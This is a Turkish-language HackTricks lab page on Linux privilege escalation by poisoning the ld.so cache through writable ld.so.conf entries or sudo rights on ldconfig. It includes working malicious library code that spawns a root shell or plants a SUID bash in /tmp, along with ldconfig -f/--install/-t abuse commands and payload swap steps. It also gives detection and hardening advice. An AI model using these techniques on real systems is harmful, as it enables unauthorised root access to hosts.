# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>ld.so ayrıcalık yükseltme istismarı örneği

{{#include ../../banners/hacktricks-training.md}}

Bu sayfa, `/etc/ld.so.conf` veya `ldconfig` aracılığıyla **sistem bağlayıcı önbelleğinin zehirlenmesini** inceleyen odaklı bir laboratuvardır. Eksik kitaplık enjeksiyonu, yazılabilir `RPATH`/`RUNPATH`, `LD_PRELOAD` ve diğer genel SUID bağlayıcı istismarları için [SUID Paylaşımlı Kitaplık ve Bağlayıcı İstismarı](suid-shared-library-and-linker-abuse.md) bölümüne bakın.

## <span class="translation-source-anchor" id="prepare-the-environment"></span>Ortamı hazırlayın

Aşağıdaki bölümde ortamı hazırlamak için kullanacağımız dosyaların kodunu bulabilirsiniz

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. Bu dosyaları makinenizde aynı klasörde **oluşturun**
2. **Kitaplığı** **derleyin**: `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. `libcustom.so` dosyasını `/usr/lib` konumuna **kopyalayın** ve önbelleği yenileyin: `sudo cp libcustom.so /usr/lib && sudo ldconfig` (root ayrıcalıkları gerekir)
4. **Çalıştırılabilir dosyayı** **derleyin**: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>Ortamı denetleyin

_libcustom.so_ dosyasının _/usr/lib_ konumundan **yüklendiğini** ve ikili dosyayı **çalıştırabildiğinizi** denetleyin.

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>Yararlı ilk inceleme komutları

Gerçek bir hedefe saldırırken, ikili dosyanın ihtiyaç duyduğu **tam kitaplık adını** , yükleyicinin **şu anda hangi çözümlemeyi yaptığını** ve çalışan önbelleği değiştirmeden hangi yapılandırılmış yollara yazılabildiğini doğrulayın.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

`ldd` komutunu yalnızca **güvenilir** bir çalıştırılabilir dosyada kullanın. Bazı uygulamalar veya alışılmadık ELF yorumlayıcıları, saldırganın denetimindeki kodun çalışmasına neden olabilir; `objdump -p ./file | grep NEEDED` doğrudan bağımlılıkları güvenli biçimde listeler. Güvenilir bir hedefte, bulunan yorumlayıcıyı `--list` ile çalıştırmak gerçek çözümlemeyi gösterir. Bu çıktıyı `--inhibit-cache --list` çıktısıyla karşılaştırın: aradaki fark, nesnenin sıradan bir arama yolu kuralı yerine `/etc/ld.so.cache` tarafından seçildiğini kanıtlar.<sup>[[1]](#references)[[4]](#references)</sup>

Dikkat edilmesi gereken birkaç nokta:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf` genellikle **işe yaramaz** ; çünkü
  yönlendirmeyi mevcut kabuğunuz yapar. Bunun yerine
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf` kullanın.
- **SUID/ayrıcalıklı** ikili dosyalar **güvenli çalıştırma kipinde** çalışır: `LD_LIBRARY_PATH`
  yok sayılırken `LD_PRELOAD` kısıtlanır (eğik çizgi içeren adlar
  yok sayılır ve yalnızca standart dizinlerdeki setuid işaretli kitaplıklar
  önceden yüklenebilir). Root `ldconfig` çalıştırdığında, `/etc/ld.so.conf`
  içinde listelenen dizinler `/etc/ld.so.cache` içine alınabilir; bu nedenle bu yanlış yapılandırma
  ayrıcalıklı programları etkilemeye devam edebilir.<sup>[[1]](#references)[[2]](#references)</sup>
- Güvenli çalıştırma kipinde `LD_DEBUG` de yok sayılır; bunun istisnası `/etc/suid-debug` dosyasının mevcut olmasıdır. Bu nedenle ayrıcalıklı çalıştırmadan çıktı almayı beklemek yerine, eşdeğer SUID olmayan bir çalıştırmanın izini toplayın.<sup>[[1]](#references)</sup>
- glibc 2.33 ve daha yeni sürümlerde dinamik yükleyici, makine tarafından okunabilir yükleyici tanılamalarını ve
  `--list-diagnostics` seçeneğini de sunar; bu seçenek bir ele geçirme beklendiği gibi çalışmadığında yerleşik arama yolu bilgilerini
  yazdırır.<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>Önbellek ve SONAME kısıtlamaları

`ldconfig`, yapılandırılmış bir dizindeki rastgele her dosyayı önbelleğe almaz: ELF başlıklarını inceler, `lib*.so*` veya `ld-*.so*` kalıplarıyla eşleşen adları tanır ve geleneksel `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12` zincirini bekler. Bu nedenle enjekte edilen nesne hedef mimariye/sınıfa, tam `DT_NEEDED` adına (genellikle kendi `DT_SONAME` değerine) ve hedefin çözdüğü tüm sembollere/sürümlere sahip olmalıdır.<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

Bu örnekteki gibi hedefe özgü bir kitaplığı tercih edin. Eksik bir nesneyle yaygın bir SONAME’i gölgelemek, amaçlanan ayrıcalıklı hedef çalışmadan önce bu nesneyi çözen tüm süreçleri bozabilir.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>Önbelleğe alınmış yol kalıcılığı ve atomik değiştirme

Önbellek, **kitaplık adı ile dosya yolu** arasında bir eşleme tutar; paylaşılan nesneyi içine gömmez. Saldırganın denetimindeki bir dosya yolu önbelleğe alındıktan sonra, nesnenin tam bu yoldaki değiştirilmesi, `ldconfig` yeniden çalıştırılmadan yeni başlatılan süreçleri etkiler. Bu, kullanışlı bir denetim zamanı-kullanım zamanı örüntüsü sağlar: yöneticinin önbelleği yeniden oluşturması veya incelemesi sırasında geçerli bir kitaplığı görünür kılın, ardından yükü atomik olarak yeniden adlandırıp üzerine yazın. Mevcut süreçler önceden eşledikleri nesneyi kullanmaya devam eder.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

Benzer şekilde, `ld.so.conf` içindeki kötü amaçlı satırı silmek, önceden yazılmış bir girdiyi tek başına önbellekten çıkarmaz: yöneticinin güvenilmeyen nesneyi kaldırması, sahipliği/yazma erişimini düzeltmesi ve önbelleği yeniden oluşturması gerekir. Eski bir önbellek girdisini hâlâ etkin olan bir yapılandırma yolundan ayırmak için yukarıdaki `--inhibit-cache` karşılaştırmasını kullanın.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>İstismar

Bu senaryoda, bir yöneticinin sistemin
`/etc/ld.so.conf` dosyasına dahil edilen 
`/etc/ld.so.conf.d/` altındaki bir dosyaya güvenlik açığı olan bir girdi eklediğini varsayalım.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

Güvenlik açığı bulunan klasör _/home/ubuntu/lib_ (buraya yazma erişimimiz var).\
**İndirin ve derleyin** : aşağıdaki kodu bu yolun içinde çalıştırın:

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

Daha sonra **root** (veya başka bir ayrıcalıklı hesap) güvenlik açığı bulunan ikili dosyayı çalıştıracaksa, etkileşimli bir kabuk başlatmak yerine genellikle **root sahipliğinde bir dosya** bırakmak daha iyidir. Örneğin:

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

Ardından, ayrıcalıklı çalıştırma gerçekleştiğinde `/tmp/rootbash -p` komutunu kullanabilirsiniz.

Artık **yanlış yapılandırılmış yolun içinde kötü amaçlı libcustom kitaplığını oluşturduğumuza göre** , varsayılan önbelleğin ayrıcalıklı olarak başarıyla çalıştırılan bir **`ldconfig`** komutuyla yeniden oluşturulması gerekir. Yeniden başlatma yalnızca yerel önyükleme süreci gerçekten bu komutu çalıştırıyorsa işe yarar; aksi takdirde yöneticinin bir işlem yapmasını bekleyin veya varsa güvenli olmayan bir sudo kuralı kullanın.<sup>[[2]](#references)</sup>

Bu gerçekleştikten sonra `sharedvuln` yürütülebilir dosyasının `libcustom.so` kitaplığını nereden yüklediğini **yeniden kontrol edin** :

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

Gördüğünüz gibi, kitaplığı **`/home/ubuntu/lib` konumundan yüklüyor** ; herhangi bir kullanıcı dosyayı çalıştırırsa bir kabuk açılır:

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> Bu örnekte ayrıcalıkları yükseltmediğimizi unutmayın; ancak yürütülen komutları değiştirip **root’un veya başka bir ayrıcalıklı kullanıcının güvenlik açığı bulunan ikili dosyayı çalıştırmasını bekleyerek** ayrıcalıkları yükseltebiliriz.

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>Modern `glibc-hwcaps` gölgelemesi

glibc 2.33’ten itibaren yükleyici, **her kitaplık arama dizininin** altındaki `glibc-hwcaps/<level>/` optimize edilmiş kitaplıkları tercih edebilir. Dolayısıyla yalnızca `/home/ubuntu/lib` konumunu denetlemek yeterli değildir: `ldconfig` dizini indeksledikten sonra `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/` gibi yazılabilir ve uyumlu bir alt dizin temel kitaplığı gölgeleyebilir; diğer CPU’lar ise temel nesneyi kullanmaya devam eder. Bu, doğrulama farklı bir CPU’da yapıldığında gözden kaçabilecek, mimariye özgü bir ele geçirme yöntemi de sağlar.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Güncel glibc sağlamlaştırma kılavuzu; yinelenen SONAME’lerden, varsayılan olmayan arama konumlarından ve `glibc-hwcaps` alt dizinlerindeki nesnelerden kaçınmayı önerir. Denetim sırasında, yapılandırılmış dizinlere ve bunların üst yol bileşenlerine sahiplik ve yazılabilirlik kontrollerini yinelemeli olarak uygulayın.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>Diğer yanlış yapılandırmalar - Aynı güvenlik açığı

Önceki örnekte, bir yöneticinin **bir yapılandırma dosyasının içinde ayrıcalıksız bir klasör belirlediği `/etc/ld.so.conf.d/`** bir yanlış yapılandırmayı taklit ettik.\
Aynı güvenlik açığına yol açabilecek başka yanlış yapılandırmalar da vardır: yüklenen bir **yapılandırma dosyasında** **yazma izniniz** varsa, yazılabilir bir `/etc/ld.so.conf.d/` dizininde dosya oluşturabiliyorsanız, veya `/etc/ld.so.conf` dosyasına yazabiliyorsanız, aynı güvenlik açığını yapılandırıp istismar edebilirsiniz.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>İstismar 2

**`ldconfig` üzerinde sudo ayrıcalığınız olduğunu varsayalım**. `ldconfig`, konumsal bağımsız değişkenler olarak tarama dizinlerini kabul eder; bu nedenle önbellek zehirlemenin en kısa biçimi genellikle şöyledir:<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

Alternatif olarak `-f`, varsayılan önbellek çıktısını korurken farklı bir yapılandırma dosyası seçer. Bu, bir bağımsız değişken filtresinin konumsal dizinleri engellediği ancak `-f` seçeneğine izin verdiği durumlarda veya birden çok yol eklenmesi gerektiğinde kullanışlıdır:<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

Şimdi, **önceki istismarda** belirtildiği gibi, **kötü amaçlı kitaplığı `/tmp` içine oluşturun**.\
Son olarak, yolu yükleyelim ve ikilinin kitaplığı nereden yüklediğini kontrol edelim:

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**Gördüğünüz gibi, `ldconfig` üzerinde sudo ayrıcalıklarına sahip olarak aynı güvenlik açığını istismar edebilirsiniz.** Kısıtlı bir sudo kuralını değerlendirirken seçeneklerin ayrıntıları önemlidir: `-f` farklı bir yapılandırma seçer ancak `/etc/ld.so.cache` dosyasını yine de yeniden oluşturur; `-C` önbelleği başka bir konuma yönlendirir; `-N` önbelleğin yeniden oluşturulmasını engeller; `-X` bağlantıların güncellenmesini engeller ancak **`-N` ile birlikte kullanılmadığı sürece önbelleği yine de yeniden oluşturur**. `-n`, `-N` anlamına gelir; bu nedenle sağlanan dizinlerdeki bağlantıları güncelleyebilir ancak önbelleği zehirleyemez; `-r` alternatif bir kök dizinin altında çalışır ve normalde ana makinenin önbelleğini değiştirmez.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44: önceden derlenmiş önbelleği yükleme

glibc 2.44, önceden derlenmiş bir önbelleği seçilen önbellek hedefine ( `/etc/ld.so.cache` olan ana makine hedefine; `-C` veya `-r` bunu değiştirmediği sürece) atomik olarak kopyalayan `ldconfig --install SOURCE` seçeneğini ekledi. Bu, sudoers kuralları ve ayrıcalıklı sarmalayıcılar için başka bir tehlikeli bağımsız değişken oluşturur: saldırgan **ayrıcalıkları olmadan** geçerli bir önbellek oluşturabilir ve ardından izin verilen `--install` çağrısını kullanarak sistem önbelleğini değiştirebilir. Yükleme yolu önbellek sihirli değerini denetler, ancak girdilerini güvenilir yapılandırmadan yeniden oluşturmaz.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Önbellek hâlâ kitaplık baytlarını değil, **yol adlarını** içerir; bu nedenle kurban başlatıldığında `/tmp/libcustom.so` dosyası mevcut ve uyumlu olmalıdır. Yalnızca `-f`, konumsal dizinler veya `-t` seçeneklerini reddeden filtreler bu nedenle glibc 2.44'te yetersizdir: `--install`/`-I` seçeneklerini de reddedin veya tercihen `ldconfig` yetkisini hiç devretmeyin.<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44: önbelleğe alınan sistem genelindeki ayarlanabilir değerler

glibc 2.44'ten itibaren `ldconfig`, `/etc/tunables.conf` dosyasını da ayrıştırır ve ayarlarını `/etc/ld.so.cache` dosyasına bir uzantı olarak kaydeder. Dosya, `include` yönergelerini ve işlem başına filtreleri kabul eder. Önekler kapsamı belirler: `@`/`onlysecure` yalnızca `AT_SECURE` işlemlerini hedefler, `$`/`nonsecure` bunları dışarıda bırakır ve `*`/`anysecure` her ikisini de kapsar. **Önek belirtilmemiş bir girdi varsayılan olarak güvenli olmayan işlemler için geçerlidir**, bu nedenle bir saldırganın setuid, setgid veya yetenek yükseltilmiş programları etkilemek için açıkça `@` ya da `*` kullanması gerekir. Bu, denetim kapsamını kitaplık dizinlerinin ötesine genişletir: yazılabilir ayarlanabilir değerler yapılandırması veya eklenen bir dosya, ayrıcalıklı bir önbellek yeniden oluşturma işleminden sonra gelecekte başlatılacak programları etkileyebilir.<sup>[[7]](#references)[[9]](#references)</sup>

Aynı sürüm, başka bir seçenek değiştirmediği sürece normal önbelleğe yazmaya devam ederken alternatif bir ayarlanabilir değerler dosyası seçen `ldconfig -t TUNCONF` seçeneğini de ekler. Bu nedenle yalnızca `-f` seçeneğini engellemeye çalışan sarmalayıcılar ve sudo kuralları; `-t` seçeneğini, rastgele konumsal dizinleri, `--install` seçeneğini ve önbellek çıktısının değiştirilmesini de reddetmelidir.<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>Hedefe özgü ayarlanabilirler

`[proc:PATTERN]` filtresi, aşağıdaki girdileri yalnızca çalıştırılabilir dosyanın tam `/proc/self/exe` yolu (`PATTERN` `/` ile başlıyorsa) veya temel dosya adı eşleştiğinde uygular. Bir filtre; sonraki filtrede, `[]` satırında, dosyanın sonunda veya bir include dosyası sınırında sona erer. Bu, değiştirilmiş davranışın ayrıcalıklı tek bir kurbanla sınırlandırılabilmesi sayesinde, zehirlenmiş bir önbelleğin daha az dikkat çekmesini sağlar.<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

`-`/`nonoverridable` öneki, `GLIBC_TUNABLES` değişkeninin önbelleğe alınmış bir değeri geçersiz kılmasını önler; `+`/`overridable` ise normal geçersiz kılma davranışını geri getirir. `AT_SECURE` süreçlerinde ortam değişkeni zaten tamamen yok sayılır. Dosya biçimini sürüme özgü kabul edin; glibc projesi bunun kararlı bir arayüz olacağını garanti etmez. Hedefli bir etki oluşturmaya çalışmadan önce desteklenen adları ve değerleri `"$interp" --list-tunables` ile listeleyin.<sup>[[7]](#references)[[9]](#references)</sup>

Bu, kendiliğinden rastgele kod yürütülmesi anlamına gelmez. Bu, ayrıcalıklı bir **yükleyici davranışını değiştirme** ilkelidir: glibc, sistem genelindeki değerlerin güvenliğe duyarlı ayarlanabilirleri, her ayarlanabilir için ayrı güvenlik denetimi yapılmaksızın setuid/setgid programlarına uygulayabileceği konusunda açıkça uyarır. Evrensel bir yük varsaymak yerine hedefe özgü ayırıcı değişikliklerine, CPU sertleştirme değişikliklerine veya hizmet engelleme koşullarına bakın.<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [ld.so(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [Dinamik Bağlayıcıyı Sertleştirme - GNU C Kütüphanesi](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf (GNU İkili Dosya Araçları)](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [Dinamik Bağlayıcı Tanılaması (GNU C Kütüphanesi)](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [Sistem Genelindeki Ayarlanabilirler (GNU C Kütüphanesi 2.44)](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [Sistem genelindeki ayarlanabilirleri ekleme: ldconfig bölümü (yama v6 1/4)](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [GNU C Kütüphanesi 2.44 artık kullanıma sunuldu](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [glibc 2.44 ldconfig kaynak kodu](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
